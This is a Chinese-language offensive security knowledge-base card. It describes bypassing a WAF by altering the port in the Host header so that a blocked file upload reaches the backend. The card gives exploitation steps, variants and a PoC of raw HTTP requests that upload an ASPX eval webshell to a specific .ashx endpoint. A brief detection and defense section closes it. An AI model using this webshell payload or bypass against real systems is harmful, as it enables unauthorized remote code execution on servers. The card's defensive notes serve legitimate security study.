---
id: web-generic-host-header-port-waf-bypass
title: WAF 按 Host/端口限定作用域：改 Host 头端口让同一恶意请求免检直达后端
type: scenario
domain: web
path: web/generic
technique: host-header-port-scope-waf-bypass
tags:
- web
- waf
- bypass
- host-header
- file-upload
- webshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V877
  verified_at: '2026-11-16T22:40:36+08:00'
  notes: '已对照原文与 18 张图核对：SITE2 上传 /jtwpt/Ashxs/BaseInfoTransfer.ashx 带 Host:xxxx.cn:880 被 WAF 拦为 404，改 Host 为不带端口或 :8888 同报文返回 200（图 10、正文），机制按实测现象归纳并标 medium，成立。修正：删去原文未出现的 8081/80/8999 具体端口，改为“menuData.json 含多个不同域名/端口入口”；Server: Microsoft-IIS/8.5 系 200 响应特征（图 09），不再归于 404 拦截响应。dedup 候选（未知方法绕 WAF 卡、Host 校验歧义卡）非同链，dup-scan 无涉及 pair。原文无受影响版本，不设 affected_versions。未验证点：WAF 具体作用域规则原文未披露，仅现象复现；TCP 端口是否切换原文表述含糊。'
url: /docs/web/generic/web-generic-host-header-port-waf-bypass/
draft: false
kb_aliases:
- 改 Host 端口绕过 WAF
- Host 头换端口 WAF 免检
- WAF 端口覆盖不全
- WAF vhost 作用域绕过
---

## 一句话结论

当 WAF 的检测规则按 `Host`（含端口）或监听端口限定作用域、而同一应用在其他端口/虚拟主机上同样可达时，把请求的 `Host` 头端口改成 WAF 未覆盖的入口（甚至保持原 TCP 目的端口只改头），同一个恶意上传请求就会绕过检测直达后端并成功落地。

## 原理

- WAF 常以虚拟主机/监听端口为单位配置规则：只保护 `site:880` 这类入口，或按 `Host` 头字符串做站点匹配。同一套应用为了兼容旧系统，往往在多个端口（80、8888、880 等）或多域名下都开放，而 WAF 只挂在其中一部分入口前。
- 后端拿到请求后只按 `Host` 选虚拟主机/路由，不关心攻击载荷是否经过 WAF；只要请求最终到达同一个应用监听器或同源后端，业务照常处理。
- 因此触发条件不是“绕过某个 payload 规则”，而是“让请求落到 WAF 不在链路上的入口”：把 `Host: target:880` 改成 `Host: target`（默认 80 语义）或 `Host: target:8888`，同一请求体原样重发即可。
- 原文实测：`POST /jtwpt/Ashxs/BaseInfoTransfer.ashx` 带 `Host: xxxx.cn:880` 时被拦截并返回 **404**（注意是 404 而非 403，容易误判为路径不存在）；仅把 `Host` 改为不带端口或非 880 端口后，同一 ASPX 上传报文返回 200 并成功落地。
- 成立的关键前提：目标应用在多端口/多 vhost 可达，且 WAF 只覆盖其中部分入口；机制细节依赖具体部署（WAF 可能按 vhost、按端口或按 Host 头正则匹配），原文未给出 WAF 配置，本卡按实测现象归纳。

## 触发条件

- WAF 对目标站点的保护按 `Host:port`/虚拟主机/监听端口缩小了作用域；
- 同一应用在其他端口或 Host 形态下可达（响应特征一致：同路径、同 Server 头、同业务返回）；
- 被拦截请求的响应有辨识特征（本例为 404 空响应），便于对比判断；
- 攻击者仍维持有效载荷与路径，仅修改 `Host` 头（或同时改用其他可达端口直连）。

## 利用步骤

1. 正常触发 WAF：发送恶意上传包，记录拦截响应（本例为 `HTTP/1.1 404`、`Content-Length` 很短），同时记录正常/放行请求的响应特征（如 `Server: Microsoft-IIS/8.5`、`X-AspNet-Version: 4.0.30319`、成功上传返回短 body）。
2. 判断应用可达面：从页面绝对 URL、`menuData.json` 等静态资源中收集其他端口/域名（原文截图中的 menuData.json 即包含多个不同域名/端口的前端入口），用 GET 探测同一路径在不同端口/`Host` 下是否返回相同应用指纹。
3. 修改 `Host` 头（保持 TCP 目的地址与 `:880` 端口，仅去掉/替换 Host 中的端口），把同一上传报文原样重发；若 Burp 目标端口也需切换，则改为直连其他端口。
4. 对比响应：若不再是 404 而是 200/业务错误，说明已绕过 WAF 到达后端；随后按盲上传流程定位落地文件（见关联卡）。
5. 对其他被 WAF 阻断的请求（SQLi/命令注入等）可复用同一入口差异做验证。

## PoC

```http
# 被 WAF 拦截（注意返回 404 而非 403）
POST /jtwpt/Ashxs/BaseInfoTransfer.ashx HTTP/1.1
Host: target.cn:880
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="uploadfile[]"; filename="1.aspx"
Content-Type: image/jpeg

<%@ Page Language="Jscript"%><%eval(Request.Item["pass"],"unsafe");%>
------x--

# 改 Host 端口后同一报文（TCP 仍到 880；或 Burp Target 端口一并改为其他可达端口）
POST /jtwpt/Ashxs/BaseInfoTransfer.ashx HTTP/1.1
Host: target.cn
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="uploadfile[]"; filename="1.aspx"
Content-Type: image/jpeg

<%@ Page Language="Jscript"%><%eval(Request.Item["pass"],"unsafe");%>
------x--

# 响应 200、Content-Length: 1（0 内容）=> WAF 已绕过，上传进入后端
```

## 变体与关联

- 变体：改 `Host` 为 IP、localhost、内部主机名或其他已开放 vhost；直接连接非 WAF 覆盖端口（8080/8888/8443）；在 CDN/反代场景用 `X-Forwarded-Host` 等头影响后端路由（与 Host 头混淆族手法相通）。
- 关联：[[web-generic-host-header-validation-bypass-ambiguity]]（Host 校验逻辑本身的端口/后缀/重复头混淆，目标是通过校验或影响路由；本卡目标是让 WAF 检测链路不命中）；[[web-generic-file-upload-unknown-http-method-waf-body-bypass]] 等上传侧解析差异绕过。
- 绕过 WAF 后的盲上传定位见 [[web-generic-file-upload-blind-timestamp-filename-bruteforce]]。

## 检测与防御

- 防御：WAF 必须覆盖应用所有对外监听端口与虚拟主机，禁止绕过 WAF 直连源站；源站安全组只允许 WAF 回源地址，其他端口不对公网开放。
- 防御：入口层对 `Host` 做严格校验，拒绝端口/主机名与监听器不一致或不在白名单中的请求（含绝对 URL、重复 Host、`X-Forwarded-Host` 情形）。
- 检测：同一路径在不同 Host/端口的响应差异（可用被动流量分析发现）；WAF 日志中出现 Host 端口变体访问；源站日志里出现未经 WAF 的同一源 IP 直连请求。
- 排查提示：WAF 拦截不一定返回 403，像本例返回 404 时，不要误判为文件不存在而放弃。
